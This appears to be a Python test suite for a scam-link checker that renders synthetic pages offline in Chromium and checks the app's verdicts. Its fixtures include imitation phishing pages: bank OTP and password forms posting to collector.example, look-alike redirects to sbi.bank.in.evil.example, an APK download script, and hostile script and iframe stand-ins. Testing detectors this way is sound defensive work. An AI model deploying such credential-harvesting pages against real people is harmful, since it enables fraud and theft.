"""Offline Chromium -> production extractor -> production JVM Investigator."""
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import tempfile
import unittest

from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parents[2]
JAVA = ROOT / "app/src/main/java/in/linkcheck/app"
ASSETS = ROOT / "app/src/main/assets"
JAR = ROOT / "tests/lib/json-20240303.jar"

# Read the actual production policy so the test cannot silently drift.
def policy():
    source = (JAVA / "BrowserReview.java").read_text()
    literal = re.search(r'private static final String POLICY = ("(?:[^"\\]|\\.)*");', source)
    if not literal:
        raise RuntimeError("Production CSP literal not found")
    return json.loads(literal.group(1))


# Synthetic pages. Domains and telephone numbers are never contacted.
CASES = [
    ("hotel scam", "https://rooms.example/", "SUSPICIOUS", False,
     '<title>Taj Hotels Official Booking</title><h1>Taj Hotels Official Booking</h1><p>Pay your deposit to confirm the room booking.</p><a href="https://wa.me/919999999999">Pay on WhatsApp</a>'),
    ("hotel travel news", "https://travel.example/", "REVIEWED", False,
     '<title>Travel news</title><h1>Taj Hotels booking update</h1><p>Never pay deposit to unknown people. Read our travel security guide before making a room booking.</p><a href="https://wa.me/919999999999">Contact the newsroom</a>'),
    ("bank credential theft", "https://verify.example/", "SUSPICIOUS", False,
     '<title>HDFC Bank official banking</title><h1>Verify account</h1><form action="https://collector.example/submit"><input type="password" name="password"><input name="otp"><button>Verify</button></form>'),
    ("label-only credential theft", "https://verify.example/", "SUSPICIOUS", False,
     '<title>Account verification</title><h1>Verify account</h1><form action="https://collector.example/submit"><label for="code">Bank OTP</label><input id="code"><button>Verify</button></form>'),
    ("submit override theft", "https://verify.example/", "SUSPICIOUS", False,
     '<title>Account verification</title><h1>Verify account</h1><form action="/verify"><input type="password"><button formaction="https://collector.example/submit">Verify</button></form>'),
    ("bank security advice", "https://help.example/", "REVIEWED", False,
     '<title>Bank security advice</title><h1>HDFC Bank security guide</h1><p>Never share your OTP or password with anyone. Contact your bank using the number on your card.</p>'),
    ("refund scam", "https://refund.example/", "STOP", False,
     '<title>Refund desk</title><h1>Receive a refund</h1><p>Receive a refund. Enter your UPI PIN.</p>'),
    ("refund advice", "https://help.example/", "REVIEWED", False,
     '<title>Refund guidance</title><h1>Receive a refund</h1><p>Never enter your UPI PIN to receive a refund. Contact the merchant through the order page for assistance.</p>'),
    ("otp scam", "https://support.example/", "STOP", True,
     '<title>Bank support</title><h1>Account support</h1><p>ओटीपी भेजें।</p>'),
    ("otp advice", "https://help.example/", "REVIEWED", True,
     '<title>Bank support</title><h1>Account support</h1><p>ओटीपी भेजें नहीं। अपने बैंक की सुरक्षा सलाह देखें और किसी के साथ जानकारी साझा न करें।</p>'),
    ("local booking scam", "https://stay.example/", "SUSPICIOUS", False,
     '<title>Munnar Rooms</title><h1>Munnar Rooms</h1><p>Pay your token to confirm the room booking.</p><a href="upi://pay?pa=example">Pay token</a>'),
    ("local homestay", "https://stay.example/", "REVIEWED", False,
     '<title>Munnar Homestay</title><h1>Munnar Homestay</h1><p>Rooms available near the tea gardens in Munnar. Contact us to ask about availability and directions.</p><a href="https://wa.me/919999999999">WhatsApp enquiries</a>'),
    ("login wall", "https://portal.example/", "INCOMPLETE", False,
     '<title>Member portal</title><h1>Sign in to continue</h1><form><input type="password" name="password"><button>Sign in</button></form>'),
    ("deceptive link", "https://notice.example/", "SUSPICIOUS", False,
     '<title>Notice</title><p>Visit the service address below for details.</p><a href="https://other.example/">https://sbi.bank.in/</a>'),
    ("refresh bank imitation", "https://portal.example/login", "SUSPICIOUS", False,
     '<title>Sign in</title><meta http-equiv="refresh" content="999; url=https://sbi.bank.in.evil.example/login">'),
    ("script bank imitation", "https://portal.example/login", "SUSPICIOUS", False,
     '<title>Sign in</title><script>window.location.replace("https://sbi.bank.in.evil.example/login");</script>'),
    ("script href installer", "https://portal.example/login", "STOP", False,
     '<title>Sign in</title><script>location.href = "/download/app.apk";</script>'),
    ("normal redirect", "https://portal.example/login", "INCOMPLETE", False,
     '<title>Sign in</title><script>location.assign("https://accounts.example/login");</script>'),
]


class PipelineTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.temp = tempfile.TemporaryDirectory()
        cls.addClassCleanup(cls.temp.cleanup)
        cls.out = Path(cls.temp.name)
        javac = [shutil.which("javac")] if shutil.which("javac") else ["java", "-m", "jdk.compiler/com.sun.tools.javac.Main"]
        subprocess.run(javac + ["-encoding", "UTF-8", "-cp", str(JAR), "-d", str(cls.out),
            str(JAVA / "Checker.java"), str(JAVA / "Investigator.java"),
            str(Path(__file__).with_name("PipelineProbe.java"))], check=True)
        cls.extractor = (ASSETS / "extract.js").read_text()
        cls.playwright = sync_playwright().start()
        cls.addClassCleanup(cls.playwright.stop)
        cls.browser = cls.playwright.chromium.launch(
            executable_path=os.environ.get("CHROME_PATH"), headless=True)
        cls.addClassCleanup(cls.browser.close)

    def test_cases(self):
        page = self.browser.new_page()
        self.addCleanup(page.close)
        requests = []
        page.route("**/*", lambda route: (requests.append(route.request.url), route.abort())[-1])
        for name, url, expected, hindi, html in CASES:
            with self.subTest(name=name):
                page.set_content(policy() + html)
                evidence = page.evaluate(self.extractor + "(" + json.dumps(url) + ")")
                json.loads(evidence)
                evidence_file = self.out / "evidence.json"
                evidence_file.write_text(evidence)
                actual = subprocess.check_output(["java", "-cp", str(self.out) + os.pathsep + str(JAR),
                    "in.linkcheck.app.PipelineProbe", url, url, str(evidence_file), str(hindi).lower()], text=True).strip()
                self.assertEqual(expected, actual, evidence)
        self.assertEqual([], requests)

    def test_policy_blocks_scripts_and_remote_resources(self):
        page = self.browser.new_page()
        self.addCleanup(page.close)
        requests = []
        page.route("**/*", lambda route: (requests.append(route.request.url), route.abort())[-1])
        page.set_content(policy() + '<script>window.hostile=true</script><img src="https://evil.example/x"><iframe src="https://evil.example/frame"></iframe><p>Visible</p>')
        self.assertIsNone(page.evaluate("window.hostile"))
        self.assertEqual([], requests)
        self.assertIn("Visible", json.loads(page.evaluate(
            self.extractor + '("https://example.org/")'))["text"])

    def test_evidence_resolution_and_privacy(self):
        page = self.browser.new_page()
        self.addCleanup(page.close)
        page.route("**/*", lambda route: route.abort())
        page.set_content(policy() + '<base href="https://collector.example/path/"><p style="display:none">Hidden text</p>'
                         '<a href="next">Next</a><form action="submit"><label for="code">Bank OTP</label>'
                         '<input id="code" value="private-code"><button formaction="/override">Verify</button></form>')
        evidence = json.loads(page.evaluate(self.extractor + '("https://example.org/start")'))
        self.assertNotIn("Hidden text", evidence["text"])
        self.assertNotIn("private-code", json.dumps(evidence))
        self.assertEqual("https://collector.example/path/next", evidence["links"][0]["href"])
        self.assertEqual("https://collector.example/path/submit", evidence["forms"][0]["action"])
        self.assertEqual("https://collector.example/override", evidence["forms"][0]["submits"][0]["formaction"])
        self.assertIn("Bank OTP", evidence["forms"][0]["fields"][0]["label"])

    def test_redirect_evidence_is_literal_and_bounded(self):
        page = self.browser.new_page()
        self.addCleanup(page.close)
        requests = []
        page.route("**/*", lambda route: (requests.append(route.request.url), route.abort())[-1])
        page.set_content(policy() + """<base href="https://portal.example/path/">
          <meta http-equiv="Refresh" content="999; URL='../next'">
          <script>
            // location.href = 'https://sbi.bank.in.evil.example/';
            var example = "location.assign('https://sbi.bank.in.evil.example/')";
            location.assign('/account');
            document.location.href = '/other';
            self.location.replace('/third');
            location.href = '/ignored' + secret;
          </script>""")
        evidence = json.loads(page.evaluate(self.extractor + '("https://example.org/")'))
        self.assertEqual([
            {"href": "https://portal.example/next", "kind": "refresh"},
            {"href": "https://portal.example/account", "kind": "script"},
            {"href": "https://portal.example/other", "kind": "script"},
            {"href": "https://portal.example/third", "kind": "script"},
        ], evidence["redirects"])
        self.assertEqual([], requests)


if __name__ == "__main__":
    unittest.main(verbosity=2)
